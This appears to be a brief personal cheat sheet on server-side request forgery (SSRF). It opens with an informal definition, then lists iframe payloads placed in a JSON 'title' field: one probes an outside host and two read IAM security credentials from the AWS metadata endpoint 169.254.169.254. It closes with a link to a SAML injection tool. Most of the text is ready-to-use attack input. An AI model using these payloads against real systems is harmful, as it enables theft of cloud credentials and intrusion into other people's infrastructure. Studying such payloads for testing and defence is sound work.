
SSRF happens when u input custom link inside other request and that request processes or redirects to that link so that og request gets manipulated and some other data gets retrived.

Identify:
```
"title": "<iframe src='http://sub.tarek.dev/probe'></iframe>"
```

Access AWS metadata:

```
"title": "<iframe src='http://169.254.169.254/latest/meta-data/iam/security-credentials/'></iframe>"

"title": "<iframe src='http://169.254.169.254/latest/meta-data/iam/security-credentials/my-app-instance-role'></iframe>"
```

SAML Response Editor:
https://github.com/0xxnum/saml_injector.git

